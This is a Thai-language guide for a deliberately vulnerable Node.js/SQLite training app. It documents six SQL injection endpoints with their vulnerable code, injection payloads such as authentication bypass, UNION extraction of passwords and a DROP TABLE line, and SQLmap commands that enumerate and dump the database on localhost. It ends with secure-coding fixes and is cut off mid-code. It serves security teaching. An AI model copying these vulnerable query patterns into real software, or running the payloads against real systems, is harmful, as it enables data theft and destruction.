# 📖 Web Security Testing Tool - คู่มือฉบับสมบูรณ์

## 📋 สารบัญ

1. [ภาพรวมโปรเจค](#ภาพรวมโปรเจค)
2. [สถาปัตยกรรมระบบ](#สถาปัตยกรรมระบบ)
3. [การติดตั้งและตั้งค่า](#การติดตั้งและตั้งค่า)
4. [ประเภทช่องโหว่ที่สร้างไว้](#ประเภทช่องโหว่ที่สร้างไว้)
5. [การใช้งาน Web Interface](#การใช้งาน-web-interface)
6. [การทดสอบด้วย SQLmap](#การทดสอบด้วย-sqlmap)
7. [การใช้งาน Automated Testing](#การใช้งาน-automated-testing)
8. [การวิเคราะห์ผลการทดสอบ](#การวิเคราะห์ผลการทดสอบ)
9. [Best Practices](#best-practices)
10. [Troubleshooting](#troubleshooting)

---

## 🎯 ภาพรวมโปรเจค

### วัตถุประสงค์

เครื่องมือนี้ถูกพัฒนาขึ้นเพื่อ:
- **การศึกษา**: เรียนรู้เกี่ยวกับ SQL Injection และการป้องกัน
- **การทดสอบ**: ฝึกใช้เครื่องมือ penetration testing
- **การตรวจสอบ**: ประเมินความปลอดภัยของ web application
- **การพัฒนา**: เข้าใจวิธีการสร้าง secure code

### ⚠️ คำเตือนสำคัญ

```
🚨 WARNING - สำคัญมาก 🚨

แอปพลิเคชันนี้มีช่องโหว่ด้านความปลอดภัยโดยเจตนา!

❌ ห้าม deploy ใน production environment
❌ ห้าม expose ออกสู่ internet  
❌ ห้ามใช้ในระบบจริง
✅ ใช้เฉพาะการเรียนรู้และทดสอบเท่านั้น
```

### คุณสมบัติหลัก

- **🎯 6 ประเภทช่องโหว่** SQL Injection ที่แตกต่างกัน
- **🌐 Web Interface** สำหรับทดสอบแบบ interactive
- **🤖 Automated Testing** ด้วย custom scripts
- **🔧 SQLmap Integration** สำหรับการทดสอบขั้นสูง
- **📊 Detailed Reporting** ระบบรายงานผลการทดสอบ
- **📚 Comprehensive Documentation** คู่มือการใช้งานที่ครบถ้วน

---

## 🏗️ สถาปัตยกรรมระบบ

### โครงสร้างไฟล์

```
test_web/
├── 📄 server.js                    # Main vulnerable web application
├── 📄 package.json                 # Node.js dependencies
├── 📄 setup.js                     # Project setup script
├── 📄 quick-test.js                # Quick demonstration
├── 📄 test-without-sqlmap.js       # Basic testing without SQLmap
├── 📄 start.bat                    # Windows startup script
├── 📄 README.md                    # Basic documentation
├── 📄 DETAILED_GUIDE.md           # This comprehensive guide
├── 📄 CLAUDE.md                    # AI assistant instructions
│
├── 📁 public/                      # Web interface files
│   └── 📄 index.html              # Interactive testing page
│
├── 📁 scripts/                     # Automation scripts
│   ├── 📄 download-sqlmap.js      # SQLmap auto-download
│   └── 📄 run-security-tests.js   # Advanced test runner
│
├── 📁 tools/                       # External security tools
│   └── 📁 sqlmap-master/          # SQLmap installation
│
├── 📁 test-results/                # Test outputs and reports
├── 📁 configs/                     # Configuration files
└── 📁 logs/                        # Application logs
```

### เทคโนโลยีที่ใช้

#### Backend Stack
- **Node.js** - JavaScript runtime environment
- **Express.js** - Web application framework
- **SQLite3** - In-memory database สำหรับทดสอบ
- **Body-parser** - HTTP request parsing
- **CORS** - Cross-origin resource sharing

#### Security Testing Tools
- **SQLmap** - Automated SQL injection testing tool
- **Custom Scripts** - JavaScript-based security testers
- **HTTP Clients** - For automated request testing

#### Frontend
- **Vanilla HTML/CSS/JavaScript** - Simple web interface
- **Bootstrap-like styling** - Clean UI design
- **AJAX/Fetch API** - Asynchronous testing

### Database Schema

```sql
-- Users Table
CREATE TABLE users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    username TEXT NOT NULL,
    password TEXT NOT NULL,
    email TEXT,
    role TEXT DEFAULT 'user'
);

-- Products Table  
CREATE TABLE products (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    name TEXT NOT NULL,
    price DECIMAL(10,2),
    description TEXT,
    category_id INTEGER
);

-- Sample Data
INSERT INTO users VALUES 
    (1, 'admin', 'admin123', 'admin@test.com', 'admin'),
    (2, 'user1', 'password1', 'user1@test.com', 'user'),
    (3, 'guest', 'guest123', 'guest@test.com', 'guest');

INSERT INTO products VALUES
    (1, 'Laptop', 999.99, 'High-performance laptop', 1),
    (2, 'Mouse', 29.99, 'Wireless mouse', 2),
    (3, 'Keyboard', 79.99, 'Mechanical keyboard', 2);
```

---

## 🛠️ การติดตั้งและตั้งค่า

### ข้อกำหนดระบบ

#### Required (จำเป็น)
- **Node.js** >= 14.0.0
- **NPM** >= 6.0.0
- **Windows/Linux/macOS** - ระบบปฏิบัติการที่รองรับ

#### Optional (สำหรับ SQLmap)
- **Python** >= 3.6
- **Git** - สำหรับดาวน์โหลด SQLmap
- **Terminal/Command Prompt** - สำหรับรันคำสั่ง

### ขั้นตอนการติดตั้ง

#### 1. Clone หรือ Download โปรเจค

```bash
# หากมี Git
git clone <repository-url>
cd test_web

# หรือ download และ extract zip file
```

#### 2. ติดตั้ง Node.js Dependencies

```bash
# ติดตั้ง packages ที่จำเป็น
npm install

# ตรวจสอบการติดตั้ง
npm list
```

#### 3. ตั้งค่าโปรเจค (Optional)

```bash
# รัน setup script สำหรับการตั้งค่าอัตโนมัติ
node setup.js
```

#### 4. ติดตั้ง Python (สำหรับ SQLmap)

**Windows:**
1. ดาวน์โหลดจาก https://www.python.org/downloads/
2. เลือก "Add Python to PATH" ขณะติดตั้ง
3. ทดสอบ: `python --version`

**macOS:**
```bash
# ใช้ Homebrew
brew install python3

# หรือดาวน์โหลดจาก python.org
```

**Linux (Ubuntu/Debian):**
```bash
sudo apt update
sudo apt install python3 python3-pip
```

#### 5. ติดตั้ง SQLmap

**วิธีที่ 1: Automatic Download**
```bash
node scripts/download-sqlmap.js
```

**วิธีที่ 2: Manual Download**
```bash
# Clone from GitHub
git clone https://github.com/sqlmapproject/sqlmap.git tools/sqlmap

# หรือ download zip และ extract ใน tools/
```

**วิธีที่ 3: Global Installation**
```bash
pip install sqlmap
```

### การตรวจสอบการติดตั้ง

```bash
# ตรวจสอบ Node.js
node --version
npm --version

# ตรวจสอบ Python
python --version
# หรือ
python3 --version

# ตรวจสอบ SQLmap
python tools/sqlmap-master/sqlmap.py --version
# หรือ (หากติดตั้งแบบ global)
sqlmap --version

# ทดสอบการทำงานของแอปพลิเคชัน
npm start
```

---

## 🎯 ประเภทช่องโหว่ที่สร้างไว้

### 1. GET Parameter SQL Injection

**Endpoint:** `GET /api/user?id={USER_ID}`

**Vulnerable Code:**
```javascript
app.get('/api/user', (req, res) => {
    const userId = req.query.id;
    
    // 🚨 VULNERABLE: Direct string concatenation
    const query = `SELECT * FROM users WHERE id = ${userId}`;
    
    db.all(query, (err, rows) => {
        // ... handle response
    });
});
```

**ตัวอย่างการโจมตี:**
```bash
# Normal request
GET /api/user?id=1

# SQL Injection attacks
GET /api/user?id=1 OR 1=1
GET /api/user?id=1 UNION SELECT 1,2,3,4
GET /api/user?id=1; DROP TABLE users--
```

**ผลที่ได้:**
- ดึงข้อมูล user ทั้งหมดได้
- สามารถดู structure ของฐานข้อมูล
- อาจทำลายข้อมูลได้

### 2. POST Parameter SQL Injection

**Endpoint:** `POST /api/login`

**Vulnerable Code:**
```javascript
app.post('/api/login', (req, res) => {
    const { username, password } = req.body;
    
    // 🚨 VULNERABLE: Direct string interpolation
    const query = `SELECT * FROM users WHERE username = '${username}' AND password = '${password}'`;
    
    db.all(query, (err, rows) => {
        if (rows.length > 0) {
            res.json({ success: true, user: rows[0] });
        } else {
            res.json({ success: false });
        }
    });
});
```

**ตัวอย่างการโจมตี:**
```javascript
// Authentication bypass
POST /api/login
{
    "username": "admin' OR '1'='1' --",
    "password": "anything"
}

// Data extraction
POST /api/login  
{
    "username": "admin' UNION SELECT 1,username,password FROM users --",
    "password": "x"
}
```

**ผลที่ได้:**
- ข้าม authentication ได้
- เข้าถึงระบบในฐานะ admin
- ดึงข้อมูล credentials ของ user อื่น

### 3. LIKE Clause SQL Injection

**Endpoint:** `GET /api/search?q={SEARCH_TERM}`

**Vulnerable Code:**
```javascript
app.get('/api/search', (req, res) => {
    const searchTerm = req.query.q;
    
    // 🚨 VULNERABLE: LIKE clause injection
    const query = `SELECT * FROM products WHERE name LIKE '%${searchTerm}%'`;
    
    db.all(query, (err, rows) => {
        res.json({ products: rows, query: query });
    });
});
```

**ตัวอย่างการโจมตี:**
```bash
# Normal search
GET /api/search?q=laptop

# SQL Injection
GET /api/search?q=%' OR '1'='1
GET /api/search?q=%' UNION SELECT 1,username,password FROM users --
```

**ผลที่ได้:**
- ค้นหาข้อมูลทั้งหมดได้
- ดึงข้อมูลจากตารางอื่น
- Bypass search filters

### 4. Union-based SQL Injection

**Endpoint:** `GET /api/product?id={PRODUCT_ID}`

**Vulnerable Code:**
```javascript
app.get('/api/product', (req, res) => {
    const productId = req.query.id;
    
    // 🚨 VULNERABLE: Union injection possibility
    const query = `SELECT id, name, price FROM products WHERE id = ${productId}`;
    
    db.all(query, (err, rows) => {
        res.json({ product: rows[0] || null, query: query });
    });
});
```

**ตัวอย่างการโจมตี:**
```bash
# Determine number of columns
GET /api/product?id=1 ORDER BY 1--
GET /api/product?id=1 ORDER BY 2--
GET /api/product?id=1 ORDER BY 3--
GET /api/product?id=1 ORDER BY 4-- (ERROR - 3 columns confirmed)

# Union attack
GET /api/product?id=1 UNION SELECT 1,username,password FROM users--
GET /api/product?id=1 UNION SELECT id,username,email FROM users--
```

**ผลที่ได้:**
- ดึงข้อมูลจากตารางอื่นๆ ได้
- รู้ structure ของฐานข้อมูล
- เข้าถึงข้อมูลที่ไม่ควรเห็น

### 5. Error-based SQL Injection

**Endpoint:** `GET /api/category?cat_id={CATEGORY_ID}`

**Vulnerable Code:**
```javascript
app.get('/api/category', (req, res) => {
    const categoryId = req.query.cat_id;
    
    // 🚨 VULNERABLE: Error-based injection
    const query = `SELECT * FROM products WHERE category_id = ${categoryId}`;
    
    db.all(query, (err, rows) => {
        if (err) {
            // 🚨 DANGEROUS: Expose error details
            res.status(500).json({ 
                error: err.message, 
                sqlError: err.message,
                query: query 
            });
            return;
        }
        res.json({ products: rows, query: query });
    });
});
```

**ตัวอย่างการโจมตี:**
```bash
# Trigger SQL errors to extract information
GET /api/category?cat_id=1'
GET /api/category?cat_id=1 AND (SELECT COUNT(*) FROM users)>0--
GET /api/category?cat_id=1 AND (SELECT username FROM users LIMIT 1)='admin'--
```

**ผลที่ได้:**
- ใช้ error messages เพื่อดึงข้อมูล
- รู้ชื่อตาราง และ column
- ทำ blind injection ได้

### 6. Cookie-based SQL Injection

**Endpoint:** `GET /api/profile` (with Cookie header)

**Vulnerable Code:**
```javascript
app.get('/api/profile', (req, res) => {
    const sessionId = req.headers.cookie ? 
        req.headers.cookie.split('sessionId=')[1] : '';
    
    // 🚨 VULNERABLE: Cookie injection
    const query = `SELECT * FROM users WHERE id = ${sessionId || 1}`;
    
    db.all(query, (err, rows) => {
        res.json({ profile: rows[0] || null, query: query });
    });
});
```

**ตัวอย่างการโจมตี:**
```bash
# Normal request
curl -H "Cookie: sessionId=1" http://localhost:3000/api/profile

# SQL Injection
curl -H "Cookie: sessionId=1 OR 1=1" http://localhost:3000/api/profile
curl -H "Cookie: sessionId=1 UNION SELECT 1,username,password FROM users" http://localhost:3000/api/profile
```

**ผลที่ได้:**
- เข้าถึงข้อมูล profile ของ user อื่น
- ดึงข้อมูลทั้งหมดในฐานข้อมูล
- ยากต่อการตรวจจับ

---

## 🌐 การใช้งาน Web Interface

### การเข้าถึง Web Interface

1. เริ่มต้นเซิร์ฟเวอร์:
```bash
npm start
```

2. เปิดเบราว์เซอร์และไปที่:
```
http://localhost:3000
```

### ส่วนประกอบของ Web Interface

#### 1. Header Section
- **คำเตือนด้านความปลอดภัย** - แจ้งเตือนเกี่ยวกับความเสี่ยง
- **ข้อมูลโปรเจค** - ชื่อและวัตถุประสงค์

#### 2. Testing Sections

**Section 1: User Lookup (GET Parameter)**
```html
<input type="number" id="userId" placeholder="User ID" value="1">
<button onclick="testUserLookup()">Test Lookup</button>
```

**การทดสอบ:**
- ใส่ `1` - ผลปกติ
- ใส่ `1 OR 1=1` - ดึงข้อมูลทั้งหมด
- ใส่ `1'` - เกิด SQL error

**Section 2: Login (POST Parameter)**
```html
<input type="text" id="username" placeholder="Username" value="admin">
<input type="password" id="password" placeholder="Password" value="admin123">
<button onclick="testLogin()">Test Login</button>
```

**การทดสอบ:**
- ใส่ `admin' OR '1'='1' --` ในช่อง username
- ใส่อะไรก็ได้ในช่อง password
- กดปุ่ม Test Login

**Section 3: Product Search**
```html
<input type="text" id="searchTerm" placeholder="Search products" value="laptop">
<button onclick="testSearch()">Test Search</button>
```

**Section 4: Product Lookup**
```html
<input type="number" id="productId" placeholder="Product ID" value="1">
<button onclick="testProduct()">Test Product</button>
```

#### 3. SQLmap Commands Section

แสดงคำสั่ง SQLmap ที่พร้อมใช้งาน:

**Basic Commands:**
```bash
python sqlmap.py -u "http://localhost:3000/api/user?id=1"
python sqlmap.py -u "http://localhost:3000/api/login" --data="username=admin&password=test"
python sqlmap.py -u "http://localhost:3000/api/search?q=test"
```

**Advanced Commands:**
```bash
python sqlmap.py -u "http://localhost:3000/api/user?id=1" --level=3 --risk=2
python sqlmap.py -u "http://localhost:3000/api/product?id=1" --technique=U --dbs
python sqlmap.py -u "http://localhost:3000/api/category?cat_id=1" --technique=E
```

### การใช้งาน Interactive Testing

#### ขั้นตอนการทดสอบแบบ Manual

1. **เลือก Section ที่ต้องการทดสอบ**
2. **กรอกข้อมูลในช่อง input**
3. **กดปุ่ม Test**
4. **ดูผลลัพธ์ใน Result box**

#### ตัวอย่าง SQL Injection Payloads

**Boolean-based Blind:**
```sql
1 OR 1=1
1 AND 1=1  
1 AND 1=2
```

**Union-based:**
```sql
1 UNION SELECT 1,2,3,4
1 UNION SELECT NULL,username,password,NULL FROM users
```

**Error-based:**
```sql
1'
1" 
1 AND (SELECT COUNT(*) FROM users)>0
```

**Time-based Blind:**
```sql
1; WAITFOR DELAY '00:00:05'--
1 AND (SELECT sleep(5))
```

### การอ่านผลลัพธ์

#### Response Format
```json
{
    "users": [
        {
            "id": 1,
            "username": "admin", 
            "password": "admin123",
            "email": "admin@test.com",
            "role": "admin"
        }
    ],
    "query": "SELECT * FROM users WHERE id = 1 OR 1=1"
}
```

#### การวิเคราะห์ผล

**🟢 Normal Response:**
- ข้อมูล 1 record
- Query ปกติ
- ไม่มี error

**🔴 SQL Injection Success:**
- ข้อมูลมากกว่า 1 record (OR 1=1)
- Query ผิดปกติ
- มี error messages
- ข้อมูลที่ไม่ควรเห็น

**🟡 SQL Error:**
- HTTP status 500
- Error messages
- SQL syntax errors

---

## 🔧 การทดสอบด้วย SQLmap

### การเตรียมความพร้อม

#### 1. ตรวจสอบการติดตั้ง
```bash
# ตรวจสอบ Python
python --version

# ตรวจสอบ SQLmap
python tools/sqlmap-master/sqlmap.py --version

# หรือ (หากติดตั้งแบบ global)
sqlmap --version
```

#### 2. เริ่มต้น Target Application
```bash
# Terminal 1: เริ่ม web app
npm start

# Terminal 2: ทดสอบว่า server ทำงาน
curl http://localhost:3000/api/endpoints
```

### การทดสอบพื้นฐาน

#### 1. GET Parameter Testing

**Basic Detection:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1"
```

**Expected Output:**
```
[INFO] testing if GET parameter 'id' is dynamic
[INFO] GET parameter 'id' is dynamic
[INFO] heuristic (basic) test shows that GET parameter 'id' might be injectable
[INFO] testing for SQL injection on GET parameter 'id'
[INFO] GET parameter 'id' is 'Generic UNION query (NULL) - 1 to 20 columns' injectable
```

**Detailed Testing:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --level=3 --risk=2 --batch
```

#### 2. POST Parameter Testing

**Basic Login Test:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/login" --data="username=admin&password=test" --batch
```

**Content-Type Header:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/login" --data='{"username":"admin","password":"test"}' --headers="Content-Type: application/json"
```

#### 3. Specific Technique Testing

**Union-based Only:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/product?id=1" --technique=U --batch
```

**Error-based Only:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/category?cat_id=1" --technique=E --batch
```

**Time-based Blind:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --technique=T --time-sec=3 --batch
```

### การทดสอบขั้นสูง

#### 1. Database Enumeration

**List Databases:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --dbs --batch
```

**List Tables:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" -D main --tables --batch
```

**List Columns:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" -D main -T users --columns --batch
```

**Dump Data:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" -D main -T users --dump --batch
```

#### 2. Advanced Options

**Custom User-Agent:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --user-agent="Mozilla/5.0 Security Scanner" --batch
```

**Custom Delay:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --delay=2 --timeout=30 --batch
```

**Multiple Threads:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --threads=5 --batch
```

#### 3. Cookie Testing

**Cookie Injection:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/profile" --cookie="sessionId=1*" --level=2 --batch
```

**Custom Cookie:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/profile" --cookie="sessionId=1; otherCookie=value" --batch
```

### การใช้งาน SQLmap Features

#### 1. Interactive Mode

**Wizard Mode:**
```bash
python tools/sqlmap-master/sqlmap.py --wizard
```

**Manual Answers:**
```
Target URL: http://localhost:3000/api/user?id=1
POST data: (Enter for None)
Injection difficulty: 1 (Normal)  
Enumeration: 1 (Basic)
```

#### 2. Batch Mode

**Automatic Testing:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --batch --smart
```

#### 3. Output Options

**Save Results:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" --output-dir="./test-results" --batch
```

**Verbose Output:**
```bash
python tools/sqlmap-master/sqlmap.py -u "http://localhost:3000/api/user?id=1" -v 3 --batch
```

### การอ่านผลลัพธ์ SQLmap

#### Injection Types Detected

**Boolean-based Blind:**
```
Type: boolean-based blind
Title: AND boolean-based blind - WHERE or HAVING clause
Payload: id=1 AND 5707=5707
```

**Union Query:**
```
Type: UNION query  
Title: Generic UNION query (NULL) - 3 columns
Payload: id=-7983 UNION ALL SELECT CONCAT(0x716b706271,0x...), NULL, NULL--
```

**Error-based:**
```
Type: error-based
Title: SQLite > 3.0 error-based - WHERE or HAVING clause
Payload: id=1 AND 1=CAST(...
```

#### Database Information

```
web server operating system: Windows
web application technology: Node.js
back-end DBMS: SQLite
```

#### Extracted Data

```
Database: main
Table: users
[3 entries]
+----+----------+----------+------------------+-------+
| id | username | password | email            | role  |
+----+----------+----------+------------------+-------+
| 1  | admin    | admin123 | admin@test.com   | admin |
| 2  | user1    | password1| user1@test.com   | user  |
| 3  | guest    | guest123 | guest@test.com   | guest |
+----+----------+----------+------------------+-------+
```

---

## 🤖 การใช้งาน Automated Testing

### Basic Testing Script

#### การรัน Test พื้นฐาน

```bash
# ทดสอบโดยไม่ใช้ SQLmap
npm test

# หรือ
node test-without-sqlmap.js
```

#### ผลลัพธ์ที่คาดหวัง

```
🔒 Basic SQL Injection Security Tester

🌐 Checking server status...
✅ Server is running

🔍 Testing Basic SQL Injection Vulnerabilities

📝 Test: GET Parameter - Basic Injection
   URL: GET /api/user?id=1' OR '1'='1
   ✅ VULNERABLE - SQL injection detected!
   📋 Query: SELECT * FROM users WHERE id = 1' OR '1'='1

📝 Test: GET Parameter - Union Injection  
   URL: GET /api/user?id=1 UNION SELECT 1,2,3,4--
   ✅ VULNERABLE - SQL injection detected!

📝 Test: POST Parameter - Authentication Bypass
   URL: POST /api/login
   ✅ VULNERABLE - SQL injection detected!

...

📊 SQL Injection Test Report
==================================================
Total Tests: 6
Vulnerable Endpoints: 6  
Success Rate: 100.0%
```

### Advanced Testing with SQLmap

#### การรัน Advanced Tests

```bash
# ทดสอบขั้นพื้นฐาน
npm run security-test

# ทดสอบขั้นสูง
npm run security-test -- --advanced
```

#### การกำหนดค่า Test Configuration

**File: `configs/sqlmap-config.json`**
```json
{
  "batch": true,
  "level": 1,
  "risk": 1, 
  "threads": 1,
  "timeout": 30,
  "retries": 3,
  "output-dir": "./test-results"
}
```

**File: `configs/test-targets.json`**
```json
{
  "base_url": "http://localhost:3000",
  "endpoints": [
    {
      "name": "user-lookup",
      "url": "/api/user?id=1",
      "method": "GET",
      "vulnerability_type": "GET Parameter Injection"
    },
    {
      "name": "login", 
      "url": "/api/login",
      "method": "POST",
      "data": "username=admin&password=test",
      "vulnerability_type": "POST Parameter Injection"
    }
  ]
}
```

### Custom Test Scripts

#### สร้าง Custom Test

**File: `custom-test.js`**
```javascript
const SecurityTester = require('./scripts/run-security-tests');

class CustomTester extends SecurityTester {
    async runCustomTests() {
        console.log('🎯 Running Custom Security Tests\n');
        
        const customTests = [
            {
                name: 'blind-injection-test',
                args: ['-u', `${this.baseUrl}/api/user?id=1`, '--technique=B', '--batch']
            },
            {
                name: 'time-based-test', 
                args: ['-u', `${this.baseUrl}/api/user?id=1`, '--technique=T', '--time-sec=5', '--batch']
            }
        ];
        
        const results = [];
        for (const test of customTests) {
            try {
                const result = await this.runSQLmapTest(test.name, test.args);
                results.push(result);
            } catch (error) {
                console.error(`Failed: ${test.name}`, error.message);
            }
        }
        
        return results;
    }
}

// การใช้งาน
async function main() {
    const tester = new CustomTester();
    const results = await tester.runCustomTests();
    tester.generateReport(results);
}

main().catch(console.error);
```

### Automated Reporting

#### Report Generation

**HTML Report:**
```javascript
function generateHTMLReport(results) {
    const html = `
    <!DOCTYPE html>
    <html>
    <head>
        <title>Security Test Report</title>
        <style>
            body { font-family: Arial, sans-serif; margin: 20px; }
            .vulnerable { color: #dc3545; }
            .secure { color: #28a745; }
            .test-result { margin: 10px 0; padding: 10px; border: 1px solid #ddd; }
        </style>
    </head>
    <body>
        <h1>🔒 Security Test Report</h1>
        <p><strong>Date:</strong> ${new Date().toLocaleString()}</p>
        <p><strong>Total Tests:</strong> ${results.length}</p>
        
        ${results.map(result => `
            <div class="test-result">
                <h3>${result.testName}</h3>
                <p class="${result.vulnerable ? 'vulnerable' : 'secure'}">
                    Status: ${result.vulnerable ? '🚨 VULNERABLE' : '✅ Secure'}
                </p>
                ${result.error ? `<p>Error: ${result.error}</p>` : ''}
            </div>
        `).join('')}
    </body>
    </html>
    `;
    
    fs.writeFileSync('test-results/report.html', html);
    console.log('📊 HTML report generated: test-results/report.html');
}
```

#### JSON Report Export

```javascript
function exportJSONReport(results) {
    const report = {
        timestamp: new Date().toISOString(),
        testSummary: {
            totalTests: results.length,
            vulnerableEndpoints: results.filter(r => r.vulnerable).length,
            successRate: (results.filter(r => r.vulnerable).length / results.length * 100).toFixed(1)
        },
        testResults: results,
        recommendations: [
            "Use parameterized queries",
            "Implement input validation", 
            "Use least privilege database accounts",
            "Implement proper error handling",
            "Regular security testing"
        ]
    };
    
    fs.writeFileSync('test-results/report.json', JSON.stringify(report, null, 2));
    console.log('📄 JSON report exported: test-results/report.json');
}
```

---

## 📊 การวิเคราะห์ผลการทดสอบ

### ประเภทของผลการทดสอบ

#### 1. Successful SQL Injection

**Indicators:**
- ✅ SQL injection detected
- ข้อมูลมากกว่าที่คาดหวัง
- เข้าถึงข้อมูลที่ไม่ควรเห็น
- Authentication bypass สำเร็จ

**Example Response:**
```json
{
    "users": [
        {"id": 1, "username": "admin", "password": "admin123"},
        {"id": 2, "username": "user1", "password": "password1"},  
        {"id": 3, "username": "guest", "password": "guest123"}
    ],
    "query": "SELECT * FROM users WHERE id = 1 OR 1=1"
}
```

#### 2. SQL Errors (Information Disclosure)

**Indicators:**
- HTTP 500 status
- SQL error messages
- Database schema information
- Table/column names exposed

**Example Error:**
```json
{
    "error": "SQLITE_ERROR: unrecognized token: \"'\"",
    "sqlError": "SQLITE_ERROR: unrecognized token: \"'\"", 
    "query": "SELECT * FROM users WHERE id = 1'"
}
```

#### 3. Blind SQL Injection

**Indicators:**
- Response time differences
- Boolean-based responses
- Content length variations
- Conditional responses

### SQLmap Output Analysis

#### Vulnerability Classification

**Critical (สีแดง):**
```
🔴 UNION query injection
🔴 Error-based injection  
🔴 Boolean-based blind injection
```

**High (สีส้ม):**
```
🟠 Time-based blind injection
🟠 Stacked queries
```

**Medium (สีเหลือง):**
```
🟡 Second-order injection
🟡 Header injection
```

#### SQLmap Technique Codes

```
B = Boolean-based blind
E = Error-based  
U = Union query-based
S = Stacked queries
T = Time-based blind
Q = Inline queries
```

#### Risk Assessment

**Risk Levels:**
```
Level 1: Low risk payloads
Level 2: Medium risk payloads  
Level 3: High risk payloads (may cause damage)
```

**Testing Levels:**
```
Level 1: GET/POST parameters only
Level 2: + HTTP Cookie header values
Level 3: + HTTP User-Agent/Referer headers
Level 4: + HTTP Accept* headers  
Level 5: + HTTP Host header
```

### การประเมินความเสี่ยง

#### Impact Assessment

**High Impact:**
- เข้าถึงข้อมูลผู้ใช้ทั้งหมด
- Authentication bypass
- Administrative access
- Data modification/deletion

**Medium Impact:**  
- เข้าถึงข้อมูลบางส่วน
- Information disclosure
- Database structure exposure

**Low Impact:**
- Error message disclosure
- Minor information leakage

#### Business Risk Calculation

```javascript
function calculateRisk(vulnerability) {
    const impact = {
        'data-breach': 10,
        'auth-bypass': 9, 
        'privilege-escalation': 8,
        'information-disclosure': 5,
        'error-exposure': 3
    };
    
    const likelihood = {
        'easy': 10,
        'medium': 7,
        'hard': 4
    };
    
    const riskScore = impact[vulnerability.type] * likelihood[vulnerability.difficulty] / 10;
    
    if (riskScore >= 8) return 'CRITICAL';
    if (riskScore >= 6) return 'HIGH';  
    if (riskScore >= 4) return 'MEDIUM';
    return 'LOW';
}
```

### Report Generation

#### Executive Summary Template

```markdown
# Executive Summary

## Risk Overview
- **Critical Vulnerabilities:** 6
- **High Risk:** 0  
- **Medium Risk:** 0
- **Low Risk:** 0

## Key Findings
1. All tested endpoints are vulnerable to SQL injection
2. Authentication can be bypassed completely
3. Full database access is possible
4. No input validation or sanitization detected

## Business Impact
- Complete compromise of user data
- Unauthorized system access
- Potential regulatory compliance violations
- Reputation damage risk

## Immediate Actions Required
1. Implement parameterized queries immediately
2. Add input validation on all user inputs
3. Implement proper error handling
4. Conduct security code review
```

#### Technical Details Template

```markdown
# Technical Findings

## Vulnerability Details

### 1. GET Parameter SQL Injection (Critical)
- **Endpoint:** /api/user?id=1
- **Parameter:** id
- **Technique:** Union-based, Boolean-based blind
- **Impact:** Full database access
- **Proof of Concept:** 
  ```
  GET /api/user?id=1 OR 1=1
  Response: All user records returned
  ```

### 2. POST Parameter SQL Injection (Critical)  
- **Endpoint:** /api/login
- **Parameters:** username, password
- **Technique:** Authentication bypass
- **Impact:** Admin access without credentials
- **Proof of Concept:**
  ```
  POST /api/login
  {"username": "admin' OR '1'='1' --", "password": "x"}
  Response: {"success": true, "user": {...}}
  ```
```

---

## 💡 Best Practices

### Secure Coding Practices

#### 1. Use Parameterized Queries

**❌ Vulnerable Code:**
```javascript
const query = `SELECT * FROM users WHERE id = ${userId}`;
```

**✅ Secure Code:**
```javascript
const query = `SELECT * FROM users WHERE id = ?`;
db.all(query, [userId], (err, rows) => {
    // Handle response
});
```

#### 2. Input Validation

**✅ Secure Implementation:**
```javascript
function validateUserId(id) {
    // Check if numeric
    if (!/^\d+$/.test(id)) {
        throw new Error('Invalid user ID format');
    }
    
    // Check range
    const numId = parseInt(id);
    if (numId < 1 || numId > 999999) {
        throw new Error('User ID out of range');
    }
    
    return numId;
}

app.get('/api/user', (req, res) => {
    try {
        const userId = validateUserId(req.query.id);
        const query = `SELECT * FROM users WHERE id = ?`;
        db.all(query, [userId], (err, rows) => {
            // Handle response safely
        });
    } catch (error) {
        res.status(400).json({ error: 'Invalid input' });
    }
});
```

#### 3. Error Handling

**❌ Vulnerable Error Handling:**
```javascript
db.all(query, (err, rows) => {
    if (err) {
        res.status(500).json({ error: err.message }); // Exposes SQL details
    }
});
```

**✅ Secure Error Handling:**
```javascript
db.all(query, (err, rows) => {
    if (err) {
        console.error('Database error:', err); // Log for debugging
        res.status(500).json({ error: 'Internal server error' }); // Generic message
    }
});
```

### Database Security

#### 1. Least Privilege Principle

```sql
-- Create limited user for application
CREATE USER 'app_user'@'localhost' IDENTIFIED BY 'strong_password';

-- Grant only necessary permissions
GRANT SELECT, INSERT, UPDATE ON myapp.users TO 'app_user'@'localhost';
GRANT SELECT ON myapp.products TO 'app_user'@'localhost';

-- Don't grant unnecessary permissions
-- NO: GRANT ALL PRIVILEGES
-- NO: GRANT DROP, ALTER, CREATE
```

#### 2. Database Configuration

```javascript
// Connection with security settings
const dbConfig = {
    host: 'localhost',
    user: 'app_user', // Limited user, not root
    password: process.env.DB_PASSWORD, // From environment
    database: 'myapp',
    ssl: {
        rejectUnauthorized: true
    },
    connectionLimit: 10,
    acquireTimeout: 60000,
    timeout: 60000
};
```

### Application Security

#### 1. Security Headers

```javascript
const helmet = require('helmet');

app.use(helmet({
    contentSecurityPolicy: {
        directives: {
            defaultSrc: ["'self'"],
            scriptSrc: ["'self'"],
